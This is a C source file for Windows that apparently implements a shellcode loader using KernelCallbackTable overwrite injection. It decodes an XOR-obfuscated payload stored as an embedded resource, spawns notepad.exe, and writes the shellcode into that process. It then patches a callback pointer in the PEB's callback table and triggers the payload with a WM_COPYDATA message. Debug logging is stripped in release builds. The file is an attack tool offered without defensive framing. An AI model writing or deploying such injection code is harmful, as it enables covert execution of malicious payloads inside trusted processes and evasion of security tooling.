#include <stdio.h>
#include <windows.h>
#include <stdarg.h>
#include "native.h"

#ifdef _DEBUG

#define LOG_INFO(...)    LogMessage("INFO", __VA_ARGS__)
#define LOG_SUCCESS(...) LogMessage("SUCCESS", __VA_ARGS__)
#define LOG_WARNING(...) LogMessage("WARNING", __VA_ARGS__)
#define LOG_ERROR(...)   LogMessage("ERROR", __VA_ARGS__)

#else

#define LOG_INFO(...) 
#define LOG_SUCCESS(...)
#define LOG_WARNING(...)
#define LOG_ERROR(...)

#endif

#ifdef _DEBUG

static void LogMessage(
    const char* level,
    const char* format,
    ...
)
{
    SYSTEMTIME st;
    GetLocalTime(&st);

    printf("[%02u:%02u:%02u.%03u] [%s] ",
        st.wHour,
        st.wMinute,
        st.wSecond,
        st.wMilliseconds,
        level);

    va_list args;
    va_start(args, format);
    vprintf(format, args);
    va_end(args);

    printf("\n");
    fflush(stdout);
}

#endif


#define IDR_PAYLOAD_BIN 101
#define XOR_KEY 0x67

typedef LONG NTSTATUS;

#ifndef NT_SUCCESS
#define NT_SUCCESS( s ) ( ( ( NTSTATUS )( s ) ) >= 0 )
#endif

typedef struct _PROCESS_BASIC_INFORMATION {
    PVOID     Reserved1;
    PVOID     PebBaseAddress;
    PVOID     Reserved2[2];
    ULONG_PTR UniqueProcessId;
    PVOID     Reserved3;
} PROCESS_BASIC_INFORMATION, * PPROCESS_BASIC_INFORMATION;

typedef NTSTATUS(NTAPI* fnNtQueryInformationProcess)(
    HANDLE ProcessHandle,
    ULONG  ProcessInformationClass,
    PVOID  ProcessInformation,
    ULONG  ProcessInformationLength,
    PULONG ReturnLength
    );

#define ProcessBasicInformation 0
#define CALLBACK_INDEX 3
#define PEB_KERNEL_CALLBACK_TABLE_OFFSET 0x58

INT main(VOID)
{
#ifdef _DEBUG   
    setvbuf(stdout, NULL, _IONBF, 0);
#endif

    STARTUPINFOA                Si = { 0 };
    PROCESS_INFORMATION         Pi = { 0 };
    PROCESS_BASIC_INFORMATION   Pbi = { 0 };
    fnNtQueryInformationProcess NtQip = { 0 };
    NTSTATUS                    Status = { 0 };
    PVOID                       CallbackTable = { 0 };
    PVOID                       OrigCallback = { 0 };
    PVOID                       RemoteShellcode = { 0 };
    PVOID                       CallbackEntry = { 0 };
    HWND                        hWnd = { 0 };
    DWORD                       OldProt = { 0 };
    SIZE_T                      Written = { 0 };
    COPYDATASTRUCT              Cds = { 0 };
    INT                         Retries = { 0 };

    /* Resource and Decryption variables */
    HRSRC                       hRes = NULL;
    HGLOBAL                     hResData = NULL;
    PBYTE                       PayloadResource = NULL;
    PBYTE                       DecryptedBuffer = NULL;
    DWORD                       PayloadSize = 0;

    /* Mutex check variables */
    HANDLE                      hMutex = NULL;
    const char* szMutexName = "Global\\verification-mutex";

#ifdef _DEBUG
    printf("[*] Callback Table Overwrite Injection - Mutex Verification\n\n");
#endif

    hRes = FindResourceA(
        NULL,
        MAKEINTRESOURCEA(IDR_PAYLOAD_BIN),
        RT_RCDATA
    );

    if (!hRes) {
        LOG_ERROR("FindResourceA failed (err=%lu)", GetLastError());
        goto Cleanup;
    }

    PayloadSize = SizeofResource(NULL, hRes);

    if (PayloadSize == 0) {
        LOG_ERROR("Resource is empty");
        goto Cleanup;
    }

    hResData = LoadResource(NULL, hRes);

    if (!hResData) {
        LOG_ERROR("LoadResource failed (err=%lu)", GetLastError());
        goto Cleanup;
    }

    PayloadResource = (PBYTE)LockResource(hResData);

    if (!PayloadResource) {
        LOG_ERROR("LockResource returned NULL");
        goto Cleanup;
    }

    DecryptedBuffer = (PBYTE)HeapAlloc(GetProcessHeap(), 0, PayloadSize);
    if (!DecryptedBuffer) {
        LOG_ERROR("HeapAlloc failed (err=%lu)", GetLastError());
        goto Cleanup;
    }

    for (DWORD i = 0; i < PayloadSize; i++) {
        DecryptedBuffer[i] = PayloadResource[i] ^ (BYTE)XOR_KEY;
    }
    LOG_SUCCESS("Decoded %lu bytes at %p (key 0x%02X)",
        PayloadSize, DecryptedBuffer, (unsigned int)XOR_KEY);

#ifdef _DEBUG
    if (PayloadSize >= 16) {
        LOG_INFO("First 16 decoded bytes: "
            "%02X %02X %02X %02X %02X %02X %02X %02X "
            "%02X %02X %02X %02X %02X %02X %02X %02X",
            DecryptedBuffer[0], DecryptedBuffer[1], DecryptedBuffer[2], DecryptedBuffer[3],
            DecryptedBuffer[4], DecryptedBuffer[5], DecryptedBuffer[6], DecryptedBuffer[7],
            DecryptedBuffer[8], DecryptedBuffer[9], DecryptedBuffer[10], DecryptedBuffer[11],
            DecryptedBuffer[12], DecryptedBuffer[13], DecryptedBuffer[14], DecryptedBuffer[15]);
    }
#endif

    /* 2. Resolve NtQueryInformationProcess */
    HMODULE hNtDll = GetModuleHandleA("ntdll.dll");
    if (!hNtDll) {
        LOG_ERROR("GetModuleHandleA(\"ntdll.dll\") failed (err=%lu)", GetLastError());
        goto Cleanup;
    }

    NtQip = (fnNtQueryInformationProcess)GetProcAddress(hNtDll, "NtQueryInformationProcess");
    if (!NtQip) {
        LOG_ERROR("GetProcAddress(\"NtQueryInformationProcess\") failed (err=%lu)", GetLastError());
        goto Cleanup;
    }

    Si.cb = sizeof(Si);
    if (!CreateProcessA("C:\\Windows\\System32\\notepad.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &Si, &Pi)) {
        goto Cleanup;
    }

    Sleep(2000);

    for (Retries = 0; Retries < 10; Retries++) {
        hWnd = FindWindowA("Notepad", NULL);
        if (hWnd) break;
        Sleep(500);
    }

    if (!hWnd) goto Cleanup;

#ifdef _DEBUG
    DWORD WndPid = 0;
    DWORD WndTid = GetWindowThreadProcessId(hWnd, &WndPid);
    LOG_INFO("hWnd=%p WndPid=%lu WndTid=%lu SpawnedPid=%lu SpawnedTid=%lu",
        hWnd,
        (unsigned long)WndPid,
        (unsigned long)WndTid,
        (unsigned long)Pi.dwProcessId,
        (unsigned long)Pi.dwThreadId);
#endif

#ifdef _DEBUG
    SIZE_T BytesRead = 0;
    DWORD LastErr = 0;
    MEMORY_BASIC_INFORMATION Mbi = { 0 };
    GetWindowThreadProcessId(hWnd, &WndPid);
#endif

    Status = NtQip(Pi.hProcess, ProcessBasicInformation, &Pbi, sizeof(Pbi), NULL);
    if (!NT_SUCCESS(Status)) {
        LOG_ERROR("NtQueryInformationProcess failed (0x%08lX)", (unsigned long)Status);
        goto Cleanup;
    }
    LOG_SUCCESS("PEB=%p PID=%llu",
        Pbi.PebBaseAddress, (unsigned long long)(ULONG_PTR)Pbi.UniqueProcessId);

#ifdef _DEBUG
    PVOID RemoteCallbackTablePtr = (PBYTE)Pbi.PebBaseAddress + PEB_KERNEL_CALLBACK_TABLE_OFFSET;
#endif

    if (!ReadProcessMemory(Pi.hProcess, (PBYTE)Pbi.PebBaseAddress + PEB_KERNEL_CALLBACK_TABLE_OFFSET, &CallbackTable, sizeof(CallbackTable),
#ifdef _DEBUG
        & BytesRead
#else
        NULL
#endif
    )) {
#ifdef _DEBUG
        LastErr = GetLastError();
        LOG_ERROR("ReadProcessMemory(KernelCallbackTable) failed (%zu/%zu, err=%lu)",
            BytesRead, sizeof(CallbackTable), LastErr);
#endif
        goto Cleanup;
    }

    CallbackEntry = (PVOID)(U_PTR(CallbackTable) + CALLBACK_INDEX * sizeof(PVOID));

#ifdef _DEBUG
    BytesRead = 0;
#endif
    if (!ReadProcessMemory(Pi.hProcess, CallbackEntry, &OrigCallback, sizeof(OrigCallback),
#ifdef _DEBUG
        & BytesRead
#else
        NULL
#endif
    )) {
#ifdef _DEBUG
        LastErr = GetLastError();
        LOG_WARNING("ReadProcessMemory(OrigCallback) failed (%zu/%zu, err=%lu)",
            BytesRead, sizeof(OrigCallback), LastErr);
#endif
    }

    RemoteShellcode = VirtualAllocEx(Pi.hProcess, NULL, PayloadSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!RemoteShellcode) {
#ifdef _DEBUG
        LastErr = GetLastError();
        LOG_ERROR("VirtualAllocEx failed (err=%lu)", LastErr);
#endif
        goto Cleanup;
    }
#ifdef _DEBUG
    LOG_INFO("Mapped RW: %p (%zu bytes)", RemoteShellcode, (size_t)PayloadSize);
#endif

    Written = 0;
    if (!WriteProcessMemory(Pi.hProcess, RemoteShellcode, DecryptedBuffer, PayloadSize, &Written) ||
        Written != PayloadSize) {
#ifdef _DEBUG
        LastErr = GetLastError();
        LOG_ERROR("WriteProcessMemory(payload) failed (%zu/%zu, err=%lu)",
            Written, (size_t)PayloadSize, LastErr);
#endif
        goto Cleanup;
    }

    OldProt = 0;
    if (!VirtualProtectEx(Pi.hProcess, RemoteShellcode, PayloadSize, PAGE_EXECUTE_READ, &OldProt)) {
#ifdef _DEBUG
        LastErr = GetLastError();
        LOG_ERROR("VirtualProtectEx(RX) failed (old=0x%lX, err=%lu)",
            (unsigned long)OldProt, LastErr);
#endif
        goto Cleanup;
    }
#ifdef _DEBUG
    LOG_INFO("Mapped RX: %p (old=0x%lX)", RemoteShellcode, (unsigned long)OldProt);
#endif

    OldProt = 0;
    if (!VirtualProtectEx(Pi.hProcess, CallbackEntry, sizeof(PVOID), PAGE_READWRITE, &OldProt)) {
#ifdef _DEBUG
        LastErr = GetLastError();
        LOG_ERROR("VirtualProtectEx(RW) failed (old=0x%lX, err=%lu)",
            (unsigned long)OldProt, LastErr);
#endif
        goto Cleanup;
    }
#ifdef _DEBUG
    LOG_INFO("Mapped RW: %p (callback[%u], old=0x%lX)",
        CallbackEntry, CALLBACK_INDEX, (unsigned long)OldProt);
#endif

    Written = 0;
    if (!WriteProcessMemory(Pi.hProcess, CallbackEntry, &RemoteShellcode, sizeof(RemoteShellcode), &Written) ||
        Written != sizeof(RemoteShellcode)) {
#ifdef _DEBUG
        LastErr = GetLastError();
        LOG_ERROR("WriteProcessMemory(callback) failed (%zu/%zu, err=%lu)",
            Written, sizeof(RemoteShellcode), LastErr);
#endif
        goto Cleanup;
    }
    LOG_SUCCESS("Patched callback[%u] (%p): %p -> %p",
        CALLBACK_INDEX, CallbackEntry, OrigCallback, RemoteShellcode);

    Cds.dwData = 0;
    Cds.cbData = 4;
    Cds.lpData = (PVOID)"test";

#ifdef _DEBUG
    HANDLE hWndThread = NULL;
    DWORD PreThreadExit = 0;
    if (WndTid != 0) {
        hWndThread = OpenThread(THREAD_QUERY_LIMITED_INFORMATION, FALSE, WndTid);
        if (hWndThread) {
            GetExitCodeThread(hWndThread, &PreThreadExit);
        }
    }
#endif

    /* Use SendMessageTimeout to check for hangs */
    DWORD_PTR dwResult = 0;
    LRESULT SmtoRet = SendMessageTimeoutA(hWnd, WM_COPYDATA, (WPARAM)NULL, (LPARAM)&Cds, SMTO_ABORTIFHUNG, 5000, &dwResult);

#ifdef _DEBUG
    LOG_INFO("SendMessageTimeoutA ret=%lld dwResult=%llu err=%lu",
        (long long)SmtoRet, (unsigned long long)dwResult, GetLastError());

    if (hWndThread) {
        DWORD PostThreadExit = 0;
        if (GetExitCodeThread(hWndThread, &PostThreadExit) && PostThreadExit != STILL_ACTIVE) {
            LOG_WARNING("Thread %lu exited (0x%08lX)", (unsigned long)WndTid, (unsigned long)PostThreadExit);
        }
        CloseHandle(hWndThread);
        hWndThread = NULL;
    }

    DWORD ProcExit = 0;
    if (GetExitCodeProcess(Pi.hProcess, &ProcExit) && ProcExit != STILL_ACTIVE) {
        LOG_WARNING("Process %lu exited (0x%08lX)", (unsigned long)Pi.dwProcessId, (unsigned long)ProcExit);
    }
#endif

#ifdef _DEBUG
    PVOID PostCallbackVal = NULL;
    SIZE_T PostVerifyRead = 0;
    if (ReadProcessMemory(Pi.hProcess, CallbackEntry, &PostCallbackVal, sizeof(PostCallbackVal), &PostVerifyRead) &&
        PostVerifyRead == sizeof(PostCallbackVal)) {
        LOG_INFO("Post-send callback[%u]: %p", CALLBACK_INDEX, PostCallbackVal);
    }
#endif

#ifdef _DEBUG
    DWORD ExitCode = 0;
    if (!GetExitCodeProcess(Pi.hProcess, &ExitCode)) {
        LOG_ERROR("GetExitCodeProcess failed (err=%lu)", GetLastError());
    }
#endif

    for (int i = 0; i < 10; i++)
    {
        SetLastError(ERROR_SUCCESS);

        hMutex = OpenMutexA(
            SYNCHRONIZE,
            FALSE,
            szMutexName
        );

        if (hMutex)
        {
            LOG_SUCCESS("Mutex opened (%d/10)", i + 1);
            break;
        }

        DWORD ErrorCode = GetLastError();

        if (ErrorCode != ERROR_FILE_NOT_FOUND)
        {
            LOG_ERROR("OpenMutexA error: %lu", ErrorCode);
        }

        Sleep(1000);
    }

    if (!hMutex) {
        LOG_WARNING("Mutex not found: %s", szMutexName);
    }

    /* Restore original callback */
    WriteProcessMemory(Pi.hProcess, CallbackEntry, &OrigCallback, sizeof(OrigCallback), &Written);
    VirtualProtectEx(Pi.hProcess, CallbackEntry, sizeof(PVOID), OldProt, &OldProt);

Cleanup:

    if (hMutex) {
        CloseHandle(hMutex);
        hMutex = NULL;
    }

    if (DecryptedBuffer) {
        HeapFree(GetProcessHeap(), 0, DecryptedBuffer);
        DecryptedBuffer = NULL;
    }

    if (Pi.hProcess) {
        CloseHandle(Pi.hProcess);
        Pi.hProcess = NULL;
    }

    if (Pi.hThread) {
        CloseHandle(Pi.hThread);
        Pi.hThread = NULL;
    }

    return 0;
}